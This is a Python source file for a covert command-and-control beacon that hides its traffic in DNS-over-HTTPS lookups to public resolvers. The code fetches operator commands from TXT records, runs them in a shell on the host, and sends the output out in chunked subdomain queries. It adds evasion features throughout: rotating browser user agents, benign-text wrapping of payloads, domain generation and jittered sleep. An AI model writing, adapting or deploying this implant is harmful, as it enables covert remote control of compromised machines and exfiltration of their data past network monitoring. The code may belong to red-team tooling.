"""DoH Beacon — covert C2 channel over DNS-over-HTTPS.

The beacon tunnels heartbeats, commands and results as DNS queries delivered
through public DoH resolvers (RFC 8485 JSON API: cloudflare-dns.com, dns.google).
Network sensors see a process doing HTTPS DNS lookups, not C2 traffic; the
operator's authoritative DNS still receives the queries from the resolver, so
the server side reuses the DNS beacon log parser (``DNSC2Server``).

Wire format (compatible with ``modules.dns_beacon``):
    hb.<beacon_id>.<ts>.<hostname>.<domain>   — heartbeat, tasks ride back in TXT
    rx.<beacon_id>.<idx>.<total>.<chunk>.<domain> — command output in chunks

Traffic profile: the beacon rotates a User-Agent and an
URI pool per request and can unwrap TXT payloads wrapped in benign-looking
text (``wrap_prefix``/``wrap_suffix``) served from the operator's DNS.

Command and result payloads are Fernet-encrypted when a key is provided.
"""

from __future__ import annotations

import base64
import json
import random
import time
import uuid
from typing import Any

DEFAULT_RESOLVER = "https://cloudflare-dns.com/dns-query"
DEFAULT_USER_AGENTS: tuple[str, ...] = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
)
DEFAULT_URI_POOL: tuple[str, ...] = ("/dns-query",)
DOH_JSON_ACCEPT = "application/dns-json"
QUERY_TIMEOUT_S = 5
MAX_QUERY_LENGTH = 253
CHUNK_LENGTH = 40
RESULT_OUTPUT_LIMIT = 2048


def _txt_from_doh_answer(answer: dict[str, Any]) -> str:
    """Extract and join TXT strings from one DoH JSON answer record.

    Args:
        answer: One entry of the DoH JSON ``Answer`` array.

    Returns:
        The concatenated TXT string without quoting artifacts.
    """
    raw = str(answer.get("data", ""))
    parts = [p.strip().strip('"') for p in raw.split('" "') if p.strip()]
    return "".join(part for part in parts if part)


def unwrap_txt(payload: str, wrap_prefix: str = "", wrap_suffix: str = "") -> str:
    """Strip a benign wrap from a TXT payload (benign prepend/append wrap).

    Args:
        payload: Raw TXT record content.
        wrap_prefix: Benign text the payload is wrapped in (leading).
        wrap_suffix: Benign text the payload is wrapped in (trailing).

    Returns:
        The unwrapped payload, or the original when no wrap is set.
    """
    result = payload
    if wrap_prefix and result.startswith(wrap_prefix):
        result = result[len(wrap_prefix) :]
    if wrap_suffix and result.endswith(wrap_suffix):
        result = result[: -len(wrap_suffix)]
    return result


class DoHBeacon:
    """DNS-over-HTTPS beacon client.

    Encodes heartbeats and command output as subdomain queries carried over
    HTTPS to a DoH resolver; commands return inside TXT record answers.

    Args:
        domain: DNS domain controlled by the operator.
        resolver_url: DoH resolver endpoint (JSON API compatible).
        beacon_id: Optional fixed beacon identifier (auto-generated when None).
        encryption_key: Optional Fernet-format key; payloads encrypted when set.
        sleep_seconds: Base interval between check-ins.
        jitter_percent: Random jitter percentage applied to sleep.
        user_agents: UA pool rotated per request (defaults to Chrome on desktop).
        uri_pool: URI paths rotated per request (defaults to /dns-query).
        wrap_prefix: Benign leading text expected around TXT payloads.
        wrap_suffix: Benign trailing text expected around TXT payloads.
        proxy: Optional proxy URL for the HTTPS requests.
        dga_seed: Optional DGA shared secret; when set the C2 domain rotates
            deterministically per window (``modules.dga.DgaGenerator``).
        dga_window_seconds: DGA rotation window in seconds.
    """

    def __init__(
        self,
        domain: str,
        resolver_url: str = DEFAULT_RESOLVER,
        beacon_id: str | None = None,
        encryption_key: str | None = None,
        sleep_seconds: int = 5,
        jitter_percent: int = 30,
        user_agents: list[str] | None = None,
        uri_pool: list[str] | None = None,
        wrap_prefix: str = "",
        wrap_suffix: str = "",
        proxy: str | None = None,
        dga_seed: str = "",
        dga_window_seconds: int = 86400,
    ) -> None:
        if not domain:
            raise ValueError("domain must not be empty")
        self.domain = domain.rstrip(".")
        self.resolver_url = resolver_url.rstrip("/")
        self.beacon_id = beacon_id or uuid.uuid4().hex[:12]
        self.sleep_seconds = sleep_seconds
        self.jitter_percent = jitter_percent
        self.user_agents = list(user_agents) if user_agents else list(DEFAULT_USER_AGENTS)
        self.uri_pool = [uri if uri.startswith("/") else f"/{uri}" for uri in (uri_pool or DEFAULT_URI_POOL)]
        self.wrap_prefix = wrap_prefix
        self.wrap_suffix = wrap_suffix
        self.proxy = proxy
        import platform

        self.hostname = platform.node() or "unknown"
        self._fernet = None
        self._dga = None
        if dga_seed:
            from modules.dga import DgaGenerator

            self._dga = DgaGenerator(seed_secret=dga_seed, window_seconds=dga_window_seconds)
        if encryption_key:
            try:
                from cryptography.fernet import Fernet

                self._fernet = Fernet(encryption_key)
            except Exception as exc:
                # Fail closed: a key the operator typed must never
                # silently degrade the channel to plaintext DNS, which
                # would also make the TXT command path unauthenticated.
                raise ValueError(f"invalid DoH Fernet key ({exc}); refusing to run the beacon unencrypted") from exc

    @property
    def current_domain(self) -> str:
        """Return the active C2 domain (DGA-rotated when a seed is set)."""
        if self._dga is not None:
            return self._dga.current_domain()
        return self.domain

    def _encode(self, data: bytes) -> str:
        """Encode bytes into the subdomain-safe alphabet.

        Args:
            data: Raw bytes to encode.

        Returns:
            Base32 (lowercase, unpadded) encoded string.
        """
        return base64.b32encode(data).decode().rstrip("=").lower()

    def _decode(self, data: str) -> bytes:
        """Decode subdomain-safe base32 back into bytes.

        Args:
            data: Base32 string (lowercase, unpadded).

        Returns:
            Decoded raw bytes.
        """
        padding = "=" * ((8 - len(data) % 8) % 8)
        return base64.b32decode(data.upper() + padding)

    def _encrypt(self, data: bytes) -> bytes:
        """Encrypt payload bytes when a Fernet key is configured."""
        if self._fernet is not None:
            return self._fernet.encrypt(data)
        return data

    def _decrypt(self, data: bytes) -> bytes:
        """Decrypt payload bytes when a Fernet key is configured."""
        if self._fernet is not None:
            return self._fernet.decrypt(data)
        return data

    def _jittered_sleep(self) -> None:
        """Sleep for the base interval plus non-deterministic jitter."""
        jitter = self.sleep_seconds * (random.random() * self.jitter_percent / 100.0)
        time.sleep(self.sleep_seconds + jitter)

    def _doh_query(self, name: str) -> dict[str, Any] | None:
        """Run one DoH JSON API query.

        Args:
            name: Fully qualified domain name to resolve.

        Returns:
            Parsed JSON response dict, None on any failure.
        """
        from urllib.parse import urlparse

        import requests

        endpoint = self.resolver_url
        if not urlparse(endpoint).path.strip("/"):
            # Bare-host resolver: the pool carries the JSON API path
            # (/dns-query for Cloudflare, /resolve for Google). A resolver
            # that already declares its path is used verbatim — appending
            # a pool URI to it would build an invalid endpoint.
            endpoint = f"{endpoint.rstrip('/')}{random.choice(self.uri_pool)}"
        headers = {
            "accept": DOH_JSON_ACCEPT,
            "user-agent": random.choice(self.user_agents),
        }
        proxies = {"http": self.proxy, "https": self.proxy} if self.proxy else None
        try:
            response = requests.get(
                endpoint,
                params={"name": name, "type": "TXT"},
                headers=headers,
                timeout=QUERY_TIMEOUT_S,
                proxies=proxies,
            )
            if response.status_code != 200:
                return None
            return response.json()
        except Exception:
            return None

    def _txt_answers(self, name: str) -> list[str]:
        """Resolve one name over DoH and return TXT answer strings.

        Args:
            name: Fully qualified domain name to resolve.

        Returns:
            List of TXT strings (unwrapped).
        """
        document = self._doh_query(name)
        if not document or document.get("Status", 1) != 0:
            return []
        answers = document.get("Answer") or []
        texts = [_txt_from_doh_answer(answer) for answer in answers if int(answer.get("type", 0)) == 16]
        return [unwrap_txt(text, self.wrap_prefix, self.wrap_suffix) for text in texts if text]

    def check_in(self) -> str | None:
        """Send heartbeat and check for pending commands.

        Returns:
            Command string when one is queued, otherwise None.
        """
        query = f"hb.{self.beacon_id}.{int(time.time())}.{self.hostname}.{self.current_domain}"
        texts = self._txt_answers(query)
        if not texts:
            return None
        payload = "".join(texts)
        if not payload or payload == "0000":
            return None
        try:
            raw = self._decode(payload)
            return self._decrypt(raw).decode("utf-8", errors="replace")
        except Exception:
            return None

    def send_result(self, command: str, output: str, exit_code: int = 0) -> int:
        """Send command output via chunked DoH TXT queries.

        Args:
            command: The executed command.
            output: Command stdout/stderr.
            exit_code: Process exit code.

        Returns:
            Number of chunks accepted by the resolver.
        """
        result_document = json.dumps(
            {
                "beacon_id": self.beacon_id,
                "command": command,
                "output": output[:RESULT_OUTPUT_LIMIT],
                "exit_code": exit_code,
                "hostname": self.hostname,
            }
        ).encode()
        encoded = self._encode(self._encrypt(result_document))
        chunks = [encoded[i : i + CHUNK_LENGTH] for i in range(0, len(encoded), CHUNK_LENGTH)]
        sent = 0
        for index, chunk in enumerate(chunks):
            query = f"rx.{self.beacon_id}.{index:04d}.{len(chunks):04d}.{chunk}.{self.current_domain}"
            if len(query) > MAX_QUERY_LENGTH:
                continue
            if self._doh_query(query) is not None:
                sent += 1
            time.sleep(0.05)
        return sent

    def run(self) -> None:
        """Main beacon loop: check-in -> execute command -> send result -> sleep.

        Commands only reach the execute path when they carry the
        operator's encrypted framing (Fernet key): an unauthenticated
        TXT injection (spoofed resolver response) is never executed.
        Command text and output stay out of stdout — a covert channel
        must not announce what it runs.
        """
        print(f"DoH Beacon {self.beacon_id} starting on {self.hostname}")
        print(f"Domain: {self.current_domain}, Resolver: {self.resolver_url}, Sleep: {self.sleep_seconds}s")
        while True:
            try:
                command = self.check_in()
                if command and command.strip():
                    if self._fernet is None:
                        time.sleep(self.sleep_seconds)
                        continue
                    from core.safe_exec import safe_run_shell

                    proc = safe_run_shell(
                        command,
                        allow=True,
                        reason="doh beacon operator command, shell syntax allowed",
                        timeout=60,
                    )
                    output = proc.stdout + proc.stderr
                    self.send_result(command, output, proc.returncode)
                self._jittered_sleep()
            except KeyboardInterrupt:
                break
            except Exception as exc:
                print(f"Error: {exc}")
                time.sleep(self.sleep_seconds)


__all__ = [
    "DEFAULT_RESOLVER",
    "DEFAULT_URI_POOL",
    "DEFAULT_USER_AGENTS",
    "DOH_JSON_ACCEPT",
    "DoHBeacon",
    "unwrap_txt",
]
